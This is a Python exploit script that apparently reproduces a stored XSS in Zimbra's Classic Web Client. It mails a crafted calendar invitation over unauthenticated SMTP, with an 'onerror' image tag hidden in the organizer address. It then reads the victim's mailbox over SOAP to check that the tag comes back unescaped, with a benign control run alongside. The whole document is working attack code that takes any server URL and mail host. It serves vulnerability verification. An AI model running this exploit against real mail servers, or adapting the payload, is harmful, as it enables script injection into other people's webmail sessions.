#!/usr/bin/env python3
"""CVE-2026-93648 -- Zimbra Classic Web Client stored XSS via calendar organizer.

WHAT THIS SCRIPT PROVES, AND WHAT IT DOES NOT
---------------------------------------------
It proves the *delivery and the reflection*: an unauthenticated SMTP peer can
put a crafted calendar invitation into a victim's mailbox, and the Classic
client's own server-side representation of that message hands the organizer
address back to the client without escaping it.

It does NOT prove script execution. Execution happens in a browser, in the
Propose New Time scheduler view; the verdict for that is carried by
`browser_verify.py`, which drives a real Chromium against the Classic UI. This
script's verdict is labelled REFLECTED, never EXECUTED, because a string in an
HTTP response is not an alert() firing.

Two requests, in this order, and the difference between them is the whole
finding:

  control   the same invitation with a benign organizer address. The organizer
            must come back as text and must not contain an injection.
  payload   the same invitation with the advisory's organizer. The organizer
            must come back with the tag intact and unescaped.

A run where the control also returns a tag proves the lab, not the bug.

USAGE
-----
    python3 poc.py -u http://host:port                       # lab
    python3 poc.py -u https://mail.example.com --smtp-host mail.example.com
    python3 poc.py -u http://host:port --container <name>    # port lookup only

The target is never spawned in-process. `-u` names an already-running server;
`--smtp-host`/`--smtp-port` name its MTA. Exit codes: 0 verified, 1 not
vulnerable, 2 inconclusive or error.
"""

import argparse
import base64
import email.utils
import http.cookiejar
import json
import os
import re
import smtplib
import socket
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

CVE = "CVE-2026-93648"

# Exit codes are part of the interface (poc-contract): a caller has to be able
# to tell "verified" from "not vulnerable" from "the run did not measure
# anything".
VERIFIED = 0
NOT_VULNERABLE = 1
INCONCLUSIVE = 2

DEFAULT_TIMEOUT = 30

# The advisory's payload, verbatim. The quoted local part is what makes it a
# valid RFC 5322 address *and* an HTML tag once the client stops escaping it.
XSS_ORGANIZER = '"<img src=x onerror=alert(document.domain)>"@attacker.example'

# The control. Same shape, same domain, same delivery path -- only the local
# part differs, and it contains no tag.
CONTROL_ORGANIZER = "organizer@attacker.example"

VICTIM = "victim@lab.test"
VICTIM_PASS = "LabVictim2026!"
ATTACKER_FROM = "attacker@attacker.example"


# ---------------------------------------------------------------------------
# target discovery
# ---------------------------------------------------------------------------
def docker_port(container, port):
    """Ask docker for the host port published for `port`. No hardcoded ports.

    `port` is either an int (25) or the published form docker prints ("8080/tcp").
    """
    import subprocess
    spec = port if isinstance(port, str) else "%d/tcp" % port
    try:
        out = subprocess.run(
            ["docker", "port", container, spec],
            capture_output=True, text=True, timeout=15,
        )
    except Exception:
        return None
    if out.returncode != 0:
        return None
    line = out.stdout.strip().splitlines()[0] if out.stdout.strip() else ""
    m = re.search(r":(\d+)$", line)
    return int(m.group(1)) if m else None


def resolve_target(args):
    """Return (http_base, host, http_port, smtp_port).

    `-u` is authoritative: the script must run against a device it did not
    start. Ports are only inferred when the caller passed a container name.
    """
    base = args.url.rstrip("/")
    u = urllib.parse.urlparse(base)
    host = u.hostname
    http_port = u.port or (443 if u.scheme == "https" else 80)

    smtp_host = args.smtp_host or host
    smtp_port = args.smtp_port
    if smtp_port is None:
        if args.container:
            smtp_port = docker_port(args.container, 25)
        if smtp_port is None:
            smtp_port = 25
    return base, host, http_port, smtp_host, smtp_port


def _docker(*argv, timeout=120):
    import subprocess
    return subprocess.run(["docker"] + list(argv), capture_output=True,
                          text=True, timeout=timeout)


def start_lab(image):
    """Start the lab image with the launch contract and nothing else.

    `docker run -itdP <image>`. No compose, no --cap-add, no --network host, no
    -v: the image is supposed to start on a machine that is not this one, and this
    is the only invocation a reader is asked to trust.
    """
    try:
        out = _docker("run", "-itdP", image)
    except Exception as e:
        return None, str(e)
    if out.returncode != 0:
        return None, (out.stderr or out.stdout).strip()[:300]
    return out.stdout.strip().splitlines()[-1].strip(), None


def wait_ready(container, timeout=1800):
    """Block on the entrypoint's own ready line. An event, not a poll.

    `docker logs -f` blocks until the line appears; the container prints it after
    zmcontrol start, so its arrival means the mailstore is serving -- which is a
    different claim from "the port is open".
    """
    import subprocess
    # Check the log already written first: `-f` reprints nothing, so on a
    # container that booted before this call it would block forever.
    try:
        if "ZIMBRA READY" in _docker("logs", container).stdout:
            return True
    except Exception:
        pass
    deadline = time.time() + timeout
    try:
        proc = subprocess.Popen(["docker", "logs", "-f", container],
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                text=True, bufsize=1)
    except Exception:
        return False
    try:
        for line in proc.stdout:
            if "ZIMBRA READY" in line:
                return True
            if time.time() > deadline:
                return False
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()
    return False


# ---------------------------------------------------------------------------
# HTTP session against the Classic client
# ---------------------------------------------------------------------------
class Client:
    def __init__(self, base, insecure=False, timeout=DEFAULT_TIMEOUT):
        self.base = base
        self.timeout = timeout
        self.jar = http.cookiejar.CookieJar()
        handlers = [urllib.request.HTTPCookieProcessor(self.jar)]
        if insecure:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            handlers.append(urllib.request.HTTPSHandler(context=ctx))
        self.opener = urllib.request.build_opener(*handlers)

    def request(self, method, path, data=None, headers=None, timeout=None):
        url = path if path.startswith("http") else self.base + path
        body = None
        hdrs = {"User-Agent": "zimbra-lab-poc/1.0"}
        if isinstance(data, dict):
            body = urllib.parse.urlencode(data).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif isinstance(data, bytes):
            body = data
        elif isinstance(data, str):
            body = data.encode()
        if headers:
            hdrs.update(headers)
        req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
        try:
            with self.opener.open(req, timeout=timeout or self.timeout) as r:
                return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)


def soap_login(client, account, password):
    """Authenticate to the Classic client over SOAP, returning the auth token.

    This is the victim's own credential, used only to read the victim's own
    mailbox. The attacker never uses it; the attacker is the SMTP peer.
    """
    envelope = """<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
 <soap:Header><context xmlns="urn:zimbra">
  <userAgent name="ZimbraWebClient - SAF3 (Mac)"/>
 </context></soap:Header>
 <soap:Body><AuthRequest xmlns="urn:zimbraAccount" password="{pw}">
  <account by="name">{acct}</account>
 </AuthRequest></soap:Body>
</soap:Envelope>""".format(pw=password, acct=account)

    status, body, _ = client.request(
        "POST", "/service/soap/",
        envelope.encode(),
        {"Content-Type": "application/soap+xml; charset=utf-8"},
    )
    if status != 200:
        return None, "SOAP AuthRequest HTTP %d: %s" % (status, body[:400])
    m = re.search(r"<authToken>(.*?)</authToken>", body, re.S)
    if not m:
        return None, "no authToken in response: %s" % body[:400]
    return m.group(1).strip(), None


def search_invitations(client, token):
    """Find invitation messages in the victim's inbox."""
    envelope = """<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
 <soap:Header><context xmlns="urn:zimbra">
  <authToken>{tok}</authToken>
  <userAgent name="ZimbraWebClient - SAF3 (Mac)"/>
 </context></soap:Header>
 <soap:Body><SearchRequest xmlns="urn:zimbraMail" types="message" limit="50">
  <query>in:inbox</query>
 </SearchRequest></soap:Body>
</soap:Envelope>""".format(tok=token)

    status, body, _ = client.request(
        "POST", "/service/soap/",
        envelope.encode(),
        {"Content-Type": "application/soap+xml; charset=utf-8"},
    )
    if status != 200:
        return [], "SearchRequest HTTP %d: %s" % (status, body[:300])
    ids = re.findall(r'<m [^>]*id="(\d+)"', body)
    return ids, None


def get_message(client, token, msg_id):
    """Fetch one message as the Classic client asks for it.

    `html=1` is what the web client sends; the response is the server-rendered
    representation the browser would receive, which is the surface under test.
    """
    envelope = """<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
 <soap:Header><context xmlns="urn:zimbra">
  <authToken>{tok}</authToken>
  <userAgent name="ZimbraWebClient - SAF3 (Mac)"/>
 </context></soap:Header>
 <soap:Body><GetMsgRequest xmlns="urn:zimbraMail">
  <m id="{mid}" html="1" max="1024000"/>
 </GetMsgRequest></soap:Body>
</soap:Envelope>""".format(tok=token, mid=msg_id)

    status, body, _ = client.request(
        "POST", "/service/soap/",
        envelope.encode(),
        {"Content-Type": "application/soap+xml; charset=utf-8"},
    )
    return status, body


# ---------------------------------------------------------------------------
# the real attack: SMTP, unauthenticated
# ---------------------------------------------------------------------------
def build_invitation(organizer, uid, recipient=VICTIM, sender=ATTACKER_FROM):
    """A minimal iTIP REQUEST invitation.

    The organizer appears twice: in the RFC 5322 `From` header and in the iCal
    ORGANIZER property. Both carry the same crafted value, because the client
    imports the organizer from the invitation component and the advisory's
    value has to survive whichever the parser consults.
    """
    dtstamp = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    dtstart = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime(time.time() + 86400))
    dtend = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime(time.time() + 86400 + 3600))

    ical = "\r\n".join([
        "BEGIN:VCALENDAR",
        "VERSION:2.0",
        "PRODID:-//lab//CVE-2026-93648//EN",
        "METHOD:REQUEST",
        "BEGIN:VEVENT",
        "UID:%s" % uid,
        "DTSTAMP:%s" % dtstamp,
        "DTSTART:%s" % dtstart,
        "DTEND:%s" % dtend,
        "SUMMARY:Quarterly planning %s" % uid,
        "ORGANIZER:mailto:%s" % organizer,
        "ATTENDEE;ROLE=REQ-PARTICIPANT;PARTSTAT=NEEDS-ACTION;RSVP=TRUE:mailto:%s" % recipient,
        "SEQUENCE:0",
        "STATUS:CONFIRMED",
        "TRANSP:OPAQUE",
        "END:VEVENT",
        "END:VCALENDAR",
        "",
    ])

    msg = "\r\n".join([
        "From: %s" % organizer,
        "To: %s" % recipient,
        "Subject: Quarterly planning %s" % uid,
        "Date: %s" % email.utils.formatdate(localtime=True),
        "Message-ID: <%s@attacker.example>" % uid,
        "MIME-Version: 1.0",
        'Content-Type: multipart/mixed; boundary="LABBOUNDARY"',
        "",
        "--LABBOUNDARY",
        'Content-Type: text/plain; charset="utf-8"',
        "",
        "Please review the proposed time.",
        "",
        "--LABBOUNDARY",
        'Content-Type: text/calendar; charset="utf-8"; method=REQUEST',
        "",
        ical,
        "--LABBOUNDARY--",
        "",
    ])
    return msg, ical


def smtp_inject(smtp_host, smtp_port, organizer, uid, timeout=60,
                recipient=VICTIM, sender=ATTACKER_FROM):
    """Deliver the invitation over SMTP with no credentials.

    This is the claim under test: the sender is unauthenticated. The
    transaction is plain SMTP on the published MTA port with no AUTH, no
    session, and no Zimbra account.
    """
    msg, ical = build_invitation(organizer, uid, recipient, sender)
    try:
        s = smtplib.SMTP(smtp_host, smtp_port, timeout=timeout)
    except Exception as e:
        return False, "connect %s:%s failed: %s" % (smtp_host, smtp_port, e), msg, ical
    try:
        s.ehlo("attacker.example")
        s.sendmail(sender, [recipient], msg.encode("utf-8"))
        return True, None, msg, ical
    except Exception as e:
        return False, "SMTP transaction failed: %s" % e, msg, ical
    finally:
        try:
            s.quit()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# observation
# ---------------------------------------------------------------------------
# The payload, as it can appear in a SOAP response. Zimbra emits the organizer
# inside XML *attributes*, so `<`, `>`, `"` arrive entity-encoded -- that is XML
# transport encoding, not HTML escaping, and an XML parser decodes it before any
# JavaScript sees the string. The measurement that matters is therefore whether
# the tag is present in the value at all, and specifically whether the
# dangerous attribute (`onerror=...`) survived intact.
#
# A second, narrower fact this run established: in the *address* attributes
# (`<e p/d/a=...>`) the server rewrites the dot in `document.domain` to a space,
# while the calendar component's own `<or a=... url=...>` keeps it intact. Both
# observations are reported; neither is assumed.
RAW_TAG_RE = re.compile(r"<img\s+src=x\s+onerror=alert\(document[. ]domain\)>", re.I)
ENCODED_TAG_RE = re.compile(
    r"&lt;img\s+src=x\s+onerror=alert\(document[. ]domain\)&gt;", re.I)
ONERROR_RE = re.compile(r"onerror=alert\(document[. ]domain\)", re.I)
ORGANIZER_ATTR_RE = re.compile(r"<or\s+a=\"([^\"]*)\"")


def find_organizer_occurrences(text):
    """Return how the payload appears in a response.

    `raw`     -- the tag literal, unencoded (an HTML sink would look like this)
    `encoded` -- the tag inside XML entity encoding (transport encoding only)
    `attr`    -- `<or a="...">`, the calendar organizer the scheduler reads
    `onerror` -- whether the attribute carrying the script survived, and with
                 which spelling of document.domain
    """
    attr = ""
    m = ORGANIZER_ATTR_RE.search(text)
    if m:
        attr = m.group(1)
    return {
        "raw": len(RAW_TAG_RE.findall(text)),
        "encoded": len(ENCODED_TAG_RE.findall(text)),
        "organizer_attr": attr,
        "onerror": len(ONERROR_RE.findall(text)),
    }


def wait_for_message(client, token, want_count, timeout=180):
    """Block until the victim's inbox holds at least `want_count` messages.

    Waiting on the observable (message count) rather than a fixed sleep: SMTP
    acceptance is not delivery, and delivery to the mailstore is asynchronous.
    """
    deadline = time.time() + timeout
    last = 0
    while time.time() < deadline:
        ids, err = search_invitations(client, token)
        if err is None:
            last = len(ids)
            if last >= want_count:
                return ids, None
        time.sleep(3)
    return [], "timed out waiting for %d messages (saw %d)" % (want_count, last)


def main():
    ap = argparse.ArgumentParser(description="%s reproducer" % CVE)
    ap.add_argument("-u", "--url",
                    help="base URL of an already-running target, e.g. http://host:port. "
                         "Omit to start the lab image with `docker run -itdP` and resolve "
                         "its ports. -u always wins over a discovered port: a target the "
                         "caller named is never overridden by one this script started.")
    ap.add_argument("--container", help="container name for `docker port` lookup")
    ap.add_argument("--smtp-host", help="MTA host (default: same as --url host)")
    ap.add_argument("--smtp-port", type=int, help="MTA port (default: docker port 25, else 25)")
    ap.add_argument("--victim", default=VICTIM)
    ap.add_argument("--victim-pass", default=VICTIM_PASS)
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification")
    ap.add_argument("--wait", type=int, default=180, help="delivery wait, seconds")
    ap.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT,
                    help="per-request timeout, seconds")
    ap.add_argument("--startup-wait", type=int, default=1800,
                    help="seconds to wait for a self-started container's ready line")
    ap.add_argument("--json", action="store_true", help="machine-readable result")
    ap.add_argument("--image", default="zimbra:10.1.20",
                    help="image to start when --url is omitted (default: zimbra:10.1.20)")
    ap.add_argument("--start", action="store_true",
                    help="start a container even if --url is given (for the capture run)")
    args = ap.parse_args()

    started = None
    if args.start or not args.url:
        started, err = start_lab(args.image)
        if started is None:
            print("INCONCLUSIVE: could not start %s: %s" % (args.image, err),
                  file=sys.stderr)
            return INCONCLUSIVE
        if not args.url:
            # Discover the published ports this run's container got. Never assume.
            http_port = docker_port(started, "8080/tcp")
            smtp_port = docker_port(started, "25/tcp")
            if not http_port or not smtp_port:
                print("INCONCLUSIVE: container %s published no 8080/25" % started,
                      file=sys.stderr)
                return INCONCLUSIVE
            args.url = "http://127.0.0.1:%s" % http_port
            args.smtp_port = args.smtp_port or int(smtp_port)
            print("started %s; http %s mta %s" % (started, http_port, smtp_port))
            if not wait_ready(started, timeout=args.startup_wait):
                print("INCONCLUSIVE: %s did not report ready in %ds; "
                      "`docker logs %s` has the install log"
                      % (started, args.startup_wait, started), file=sys.stderr)
                return INCONCLUSIVE

    base, host, http_port, smtp_host, smtp_port = resolve_target(args)
    results = []

    def emit(name, observed, expected, ok):
        results.append({"check": name, "observed": observed,
                        "expected": expected, "ok": ok})

    client = Client(base, insecure=args.insecure, timeout=args.timeout)

    # --- reachability ------------------------------------------------------
    # The Classic client's entry point. On a single-server install mailboxd serves
    # it at /mail; behind nginx it is /zimbra/mail. Try both and record which
    # answered, because the difference tells a reader which topology they hit.
    entry = None
    for candidate in ("/mail", "/zimbra/mail"):
        try:
            status, body, _ = client.request("GET", candidate)
        except Exception as e:
            status, body = 0, str(e)
        if status in (200, 302, 301):
            entry = candidate
            break
    emit("target answers on the Classic client entry point",
         "HTTP %s at %s" % (status, entry or "neither /mail nor /zimbra/mail"),
         "HTTP 200/302", entry is not None)

    if status == 0:
        finish(results, INCONCLUSIVE, args, base, smtp_host, smtp_port)
        return INCONCLUSIVE

    # --- victim session ----------------------------------------------------
    token, err = soap_login(client, args.victim, args.victim_pass)
    emit("victim authenticates (this is the reader, not the attacker)",
         "token acquired" if token else "failed: %s" % (err or "")[:120],
         "token acquired", bool(token))
    if not token:
        finish(results, INCONCLUSIVE, args, base, smtp_host, smtp_port)
        return INCONCLUSIVE

    before_ids, _ = search_invitations(client, token)
    before = len(before_ids)

    # --- control: benign organizer, same path ------------------------------
    ctl_uid = "ctl-%s" % uuid.uuid4().hex[:12]
    ok, err, ctl_msg, ctl_ical = smtp_inject(
        smtp_host, smtp_port, CONTROL_ORGANIZER, ctl_uid,
        timeout=args.timeout, recipient=args.victim)
    emit("control invitation accepted over unauthenticated SMTP",
         "accepted" if ok else "rejected: %s" % (err or "")[:160],
         "accepted", ok)

    # --- payload: the advisory's organizer --------------------------------
    pay_uid = "pay-%s" % uuid.uuid4().hex[:12]
    ok2, err2, pay_msg, pay_ical = smtp_inject(
        smtp_host, smtp_port, XSS_ORGANIZER, pay_uid,
        timeout=args.timeout, recipient=args.victim)
    emit("payload invitation accepted over unauthenticated SMTP",
         "accepted" if ok2 else "rejected: %s" % (err2 or "")[:160],
         "accepted", ok2)

    if not ok and not ok2:
        finish(results, INCONCLUSIVE, args, base, smtp_host, smtp_port)
        return INCONCLUSIVE

    # --- delivery ----------------------------------------------------------
    ids, derr = wait_for_message(client, token, before + 2, timeout=args.wait)
    emit("both invitations reach the victim's mailbox",
         "%d message(s)" % len(ids) if not derr else derr,
         "at least %d messages" % (before + 2), derr is None)

    # The two newest messages: control and payload both landed, so identify
    # them by content rather than by order.
    ctl_body = pay_body = ""
    for mid in ids[:10]:
        st, body = get_message(client, token, mid)
        if st != 200:
            continue
        # Identify each message by the subject marker poc.py set, not by the
        # payload's spelling: the organizer is entity-encoded in transport, and
        # the address attributes have document.domain normalised, so matching on
        # the literal tag silently finds nothing.
        if pay_uid in body:
            pay_body = pay_body or body
        elif ctl_uid in body:
            ctl_body = ctl_body or body

    # --- the two measurements that carry the finding ----------------------
    if ctl_body:
        c = find_organizer_occurrences(ctl_body)
        c_ok = (c["raw"] == 0 and c["encoded"] == 0 and c["onerror"] == 0)
        emit("control organizer carries no tag anywhere in the message",
             "raw=%d encoded=%d onerror=%d" % (c["raw"], c["encoded"], c["onerror"]),
             "all zero", c_ok)
    else:
        emit("control organizer carries no tag anywhere in the message",
             "control message not found", "found", False)

    if pay_body:
        p = find_organizer_occurrences(pay_body)
        # The organizer reaches the scheduler from the calendar component's own
        # attribute. The claim under test is that the tag survives there with its
        # event handler intact -- because that string is what
        # ZmFreeBusySchedulerView writes through innerHTML.
        p_ok = p["onerror"] >= 1 and ("img" in p["organizer_attr"].lower())
        emit("payload organizer reaches the client with its handler intact (REFLECTED)",
             "onerror=%d attr=%s" % (p["onerror"], (p["organizer_attr"] or "-")[:28]),
             "onerror>=1 in <or a=>", p_ok)
    else:
        emit("payload organizer reaches the client with its handler intact (REFLECTED)",
             "payload message not found", "onerror>=1 in <or a=>", False)

    # --- what can and cannot be concluded ---------------------------------
    #
    # Exit 1 means "the target answered and the bug is not there". It is the one
    # answer that must never be given without having reached the sink, so the
    # states below are separated rather than collapsed into "not all checks
    # passed". Measured on this lab: an MTA that accepts both messages and then
    # defers delivery produced a full sheet of FAIL rows and exit 1, telling an
    # operator that a real Zimbra with a stalled queue was not vulnerable. That
    # is the same class of error as trusting the content-filter file instead of
    # the running postfix -- a property of the environment reported as a
    # property of the target.
    #
    #   queue did not drain            -> INCONCLUSIVE: nothing was measured
    #   one message arrived            -> INCONCLUSIVE: a control that did not
    #                                     run cannot license a verdict, even if
    #                                     the payload would have carried the tag
    #   both arrived, payload clean    -> NOT_VULNERABLE: the only state that
    #                                     supports it
    #   both arrived, payload carries  -> VERIFIED
    #     the tag, control clean
    if all(r["ok"] for r in results):
        verdict = VERIFIED
    elif derr is not None or not ctl_body or not pay_body:
        missing = []
        if derr is not None:
            missing.append("queue not drained")
        if not ctl_body:
            missing.append("control not found")
        if not pay_body:
            missing.append("payload not found")
        emit("the run reached the point where a verdict is possible",
             "; ".join(missing), "both messages read", False)
        verdict = INCONCLUSIVE
    else:
        # Both messages were read and the payload genuinely lacks the handler.
        verdict = NOT_VULNERABLE
    finish(results, verdict, args, base, smtp_host, smtp_port,
           pay_ical=pay_ical, ctl_ical=ctl_ical,
           markers={"control": ctl_uid, "payload": pay_uid})
    return verdict


def finish(results, code, args, base, smtp_host, smtp_port, pay_ical=None, ctl_ical=None,
           markers=None):
    if args.json:
        print(json.dumps({"cve": CVE, "verdict_code": code, "checks": results,
                          "markers": markers or {}}, indent=2))
        return

    # The one line an operator greps for. Measured: the pass/fail table above is
    # the only place the outcome appeared, so `poc.py ... | grep '^RESULT '` read
    # nothing and a wrapper script had to parse the prose headline instead.
    print("RESULT %d %s" % (code, {0: "VERIFIED", 1: "NOT_VULNERABLE", 2: "INCONCLUSIVE"}.get(code, "?")))

    print("%s -- Zimbra Classic Web Client stored XSS via calendar organizer" % CVE)
    print("target %s   mta %s:%s\n" % (base, smtp_host, smtp_port))
    width = max(len(r["check"]) for r in results) + 2
    # The observed column is sized to the data, with a hard cap so one long
    # diagnosis does not push every other row off the screen. Measured: at a flat
    # 46 characters the INCONCLUSIVE row read "the queue never drained; the
    # control invitatio", cutting off the half of the diagnosis an operator needs
    # in order to know whether to look at the MTA or at the mailbox.
    obs_width = min(max(len(r["observed"]) for r in results), 72)
    for r in results:
        print("  %-*s %-*s %-24s %s" % (
            width, r["check"], obs_width, r["observed"][:obs_width],
            r["expected"][:24], "OK" if r["ok"] else "FAIL"))

    print()
    if code == 0:
        print("HEADLINE: REFLECTED -- an unauthenticated SMTP peer placed a calendar")
        print("invitation in the victim's mailbox and the Classic client's server-side")
        print("representation returned the organizer address with the tag intact.")
        print("This is a reflection verdict. Execution is measured by browser_verify.py,")
        print("which drives the Propose New Time view in a real browser; do not read")
        print("the line above as script execution.")
    elif code == 1:
        print("HEADLINE: NOT VULNERABLE on the measured checks -- the payload did not")
        print("come back unescaped, or the control also carried a tag.")
    else:
        print("HEADLINE: INCONCLUSIVE -- the run could not reach a verdict. Either the")
        print("delivery never completed, or only one of the two invitations could be")
        print("read back. The FAIL rows above name which. Exit 1 (NOT VULNERABLE) is")
        print("reserved for a run where both messages arrived and were read, and is")
        print("not claimed here.")

    if markers:
        print()
        print("This run sent two invitations. Hand these markers to the browser")
        print("script, which uses them to pick each one out of the victim's inbox:")
        print("  browser_verify.py -u %s \\" % base)
        print("      --control-marker %s --payload-marker %s" % (markers["control"], markers["payload"]))


if __name__ == "__main__":
    sys.exit(main())

